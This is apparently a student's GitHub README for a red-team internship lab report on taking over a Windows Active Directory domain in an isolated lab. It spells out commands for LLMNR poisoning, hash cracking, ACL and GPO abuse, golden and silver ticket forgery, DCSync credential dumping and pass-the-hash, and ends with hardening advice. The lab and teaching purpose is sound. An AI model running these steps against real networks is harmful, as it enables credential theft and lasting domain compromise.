<div align="center">

<img src="https://img.shields.io/badge/Cyberster-Red%20Team%20Internship-red?style=for-the-badge&logo=shield&logoColor=white"/>
<img src="https://img.shields.io/badge/Week-08-darkred?style=for-the-badge"/>
<img src="https://img.shields.io/badge/Track-Offensive%20Security-black?style=for-the-badge"/>

# 🛡️ Week 08 — AD Domain Dominance & Advanced Persistence
### Cyberster Red Team Internship

**Juraij Sadaqat | Roll No: CSI-B1-617**

</div>

---

## 📋 Overview

This repository contains the **Week 08 Technical Lab Report** from my Red Team Internship at **Cyberster**. This week focused on moving from a standard domain user to full Domain Administrator and establishing advanced persistence across a Windows Active Directory Forest — all performed in an isolated, authorized VirtualBox lab environment.

---

## 📄 Full Report

| Document | Link |
|---|---|
| 📘 Week 08 Full Report (DOCX) | [📥 Click Here to View Report](https://github.com/juraijmughal378-png/Cyberster-Red-Team-Internship-Week-8-AD-Domain-Dominance-Advanced-Persistence/blob/main/Week08_Final_Report_Juraij.docx) |

---

## 🎯 Tasks Covered

### ✅ Task 01 — LLMNR/NBT-NS Poisoning — Initial Credential Theft

Intercepting network broadcast requests to steal NTLMv2 password hashes from victim machines:

| Step | Action | Tool |
|---|---|---|
| 1 | Identify network interface | `ip a` |
| 2 | Launch poisoner | Responder |
| 3 | Trigger LLMNR broadcast from victim | `\\fake-share` |
| 4 | Capture NTLMv2 hash | Responder |
| 5 | Save hash to file | nano / cat |
| 6 | Identify hash type | hashid |
| 7 | Crack offline | John / Hashcat Mode 5600 |

```bash
# Launch Responder
sudo responder -I eth0 -dwv

# Crack captured NTLMv2 hash
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
john --format=netntlmv2 hash.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

**Result:** NTLMv2 hash successfully captured from victim machine (CSC-PC) — initial credentials obtained.

---

### ✅ Task 02 — ACL Abuse & GPO Abuse — Privilege Escalation

Abusing misconfigured Active Directory permissions to escalate to Domain Admin without any software exploit:

**Dangerous ACL Permissions Targeted:**

| Permission | Impact |
|---|---|
| GenericWrite | Modify any attribute of target object |
| AllExtendedRights | Force password resets and extended operations |
| WriteDACL | Modify the permission list of the object |
| WriteOwner | Take ownership of the object |
| GenericAll | Full control — equivalent to Domain Admin |

```powershell
# Part A — BloodHound enumeration
SharpHound.exe -c All

# Part B — Grant DCSync rights via PowerView
Import-Module .\PowerView.ps1
Add-DomainObjectAcl -TargetIdentity "corp.local" -PrincipalIdentity "your_user" -Rights DCSync

# Part C — GPO Abuse via SharpGPOAbuse
SharpGPOAbuse.exe --AddLocalAdmin --UserAccount your_user --GPOName "Workstation Policy"
gpupdate /force
net localgroup administrators
```

**Result:** DCSync rights granted to attacker account. Local admin access established on all domain workstations via malicious GPO.

---

### ✅ Task 03 — Golden & Silver Ticket Attacks — Kerberos Forgery

Forging Kerberos authentication tickets for persistent, stealthy domain-wide access:

**Golden Ticket vs Silver Ticket:**

| | Golden Ticket | Silver Ticket |
|---|---|---|
| **Hash Used** | KRBTGT hash | Service account hash |
| **Access Scope** | Entire domain | Single service only |
| **DC Contact** | Required for validation | Not required |
| **Persistence** | Domain-wide, 10 years | Service-specific |

```bash
# Golden Ticket — forge domain-wide TGT
privilege::debug
kerberos::golden /domain:corp.local /sid:S-1-5-21-XXXX /krbtgt:HASH /user:Administrator /id:500 /ptt

# Silver Ticket — forge service-specific TGS
kerberos::golden /domain:S6VQ.LOCAL /sid:S-1-5-21-XXXX /target:DC /service:cifs /rc4:HASH /user:Administrator /ptt

# Verify access
dir \\DC\c$
```

**Result:** Golden Ticket forged with 10-year validity — Domain Admin access achieved. Silver Ticket forged for CIFS service — stealthy file share access with zero DC contact.

---

### ✅ Task 04 — DCSync & NTDS.dit Extraction — Full Domain Dump

Mimicking a Domain Controller to extract all credential hashes from Active Directory:

```bash
# Method 1 — Mimikatz DCSync (Windows)
privilege::debug
lsadump::dcsync /domain:corp.local /user:Administrator
lsadump::dcsync /domain:corp.local /user:krbtgt

# Method 2 — Impacket secretsdump (Kali Linux)
secretsdump.py corp.local/username:Password@DC-IP

# Pass-the-Hash verification
evil-winrm -i DC-IP -u Administrator -H NTLM_HASH
```

**Result:** All domain NTLM hashes extracted including Administrator and KRBTGT. Pass-the-Hash confirmed active Domain Admin access.

---

## ⚔️ Complete Attack Chain

```
Initial Network Access
         │
         ▼
LLMNR/NBT-NS Poisoning (Responder)
         │
         ▼
NTLMv2 Hash Captured → Offline Cracking
         │
         ▼
Valid Domain Credentials Obtained
         │
         ▼
BloodHound ACL Analysis
         │
         ▼
DCSync Rights Granted (PowerView)
         │
         ├──► GPO Abuse → Local Admin on All Workstations
         │
         ▼
DCSync Attack (Mimikatz / Impacket)
         │
         ├──► Golden Ticket → 10-Year Domain Admin Persistence
         │
         ├──► Silver Ticket → Stealthy Service Access (No DC)
         │
         ▼
Complete Domain Compromise ✅
```

---

## 🔒 Persistence Strategy

| Method | Description | Survives Password Change? |
|---|---|---|
| **Golden Ticket** | Forged TGT using KRBTGT hash — 10 year validity | ✅ Yes |
| **DCSync Rights** | Sleeper account retains replication rights | ✅ Yes |
| **Malicious GPO** | Auto-applies local admin on every GP refresh | ✅ Yes |
| **KRBTGT Hash** | Forge new Golden Tickets anytime offline | ✅ Yes |

---

## 🛡️ Security Hardening Recommendations

| Attack | Immediate Fix | Long-Term Solution | Priority |
|---|---|---|---|
| LLMNR/NBT-NS Poisoning | Disable LLMNR & NBT-NS via GPO | Network monitoring for anomalous broadcasts | 🔴 CRITICAL |
| ACL Abuse | Audit all AD object permissions | Principle of Least Privilege enforcement | 🔴 CRITICAL |
| Golden Ticket | Rotate KRBTGT password **twice** | Microsoft Defender for Identity deployment | 🔴 CRITICAL |
| DCSync | Restrict replication rights to DCs only | Monitor Event ID 4662 on non-DC machines | 🔴 CRITICAL |

**Critical Fixes:**
```powershell
# Disable LLMNR via GPO
# Computer Configuration → DNS Client → Turn off multicast name resolution → Enabled

# Rotate KRBTGT password twice (mandatory — single rotation is NOT enough)
# Use Microsoft KrbtgtKeys.ps1 script

# Audit DCSync rights
Get-ObjectAcl -DistinguishedName "DC=corp,DC=local" -ResolveGUIDs | 
  Where-Object {$_.ActiveDirectoryRights -match "DS-Replication"}
```

---

## 🧰 Tools & Technologies Used

![Kali Linux](https://img.shields.io/badge/Kali_Linux-557C94?style=flat&logo=kali-linux&logoColor=white)
![PowerShell](https://img.shields.io/badge/PowerShell-5391FE?style=flat&logo=powershell&logoColor=white)
![Windows](https://img.shields.io/badge/Windows_7_Pro-0078D6?style=flat&logo=windows&logoColor=white)

| Tool | Category | Purpose |
|---|---|---|
| Responder | Credential Capture | LLMNR/NBT-NS poisoning |
| Hashcat | Cracking | NTLMv2 offline cracking (Mode 5600) |
| John the Ripper | Cracking | NTLMv2 hash cracking |
| BloodHound | Enumeration | ACL attack path analysis |
| SharpHound | Enumeration | AD data collection |
| PowerView | Exploitation | ACL modification, DCSync rights |
| SharpGPOAbuse | Exploitation | Malicious GPO creation |
| Mimikatz | Exploitation | Golden/Silver tickets, DCSync |
| Impacket | Exploitation | Remote DCSync, secretsdump |
| Evil-WinRM | Post-Exploitation | Pass-the-Hash verification |

---

## 📁 Repository Structure

```
📦 Cyberster-Red-Team-Internship-Week-08
 ┣ 📄 Week08_Final_Report_Juraij.docx   ← Full technical lab report with screenshots
 ┗ 📄 README.md                          ← This file
```

---

## 🔑 Key Takeaways

> *"The biggest lesson this week: misconfigured permissions are more dangerous than software bugs. Most of these attacks required zero CVEs — just default settings, excessive trust, and legacy protocols that should have been disabled years ago."*

- **LLMNR/NBT-NS** are enabled by default and hand attackers the first credential for free
- **A single overpermissioned ACL** can hand an attacker complete domain control silently
- **KRBTGT is the master key** — whoever holds it owns the entire domain indefinitely
- **DCSync is invisible** — it abuses a legitimate Windows feature, not a vulnerability
- **The fix is configuration** — not patches, not new software — just proper settings

---

## 👤 Author

| Field | Details |
|---|---|
| **Name** | Juraij Sadaqat |
| **Roll No** | CSI-B1-617 |
| **Program** | Cyberster Red Team Internship |
| **Track** | Red Team / Offensive Security |
| **Week** | Week 08 |
| **Lab Environment** | Kali Linux + Windows 7 Pro — VirtualBox |
| **Date** | 29-04-2026 |

---

## ⚠️ Disclaimer

> All techniques demonstrated in this report were performed **exclusively in an authorized, isolated VirtualBox lab environment** as part of the Cyberster Red Team Internship program. This repository is strictly for **educational purposes only**. Unauthorized use of these techniques against real systems without explicit written permission is **illegal and unethical**.

---

<div align="center">

**⚔️ Cyberster Red Team Internship | Week 08 | AD Domain Dominance & Advanced Persistence ⚔️**

*— Juraij Sadaqat | CSI-B1-617*

</div>
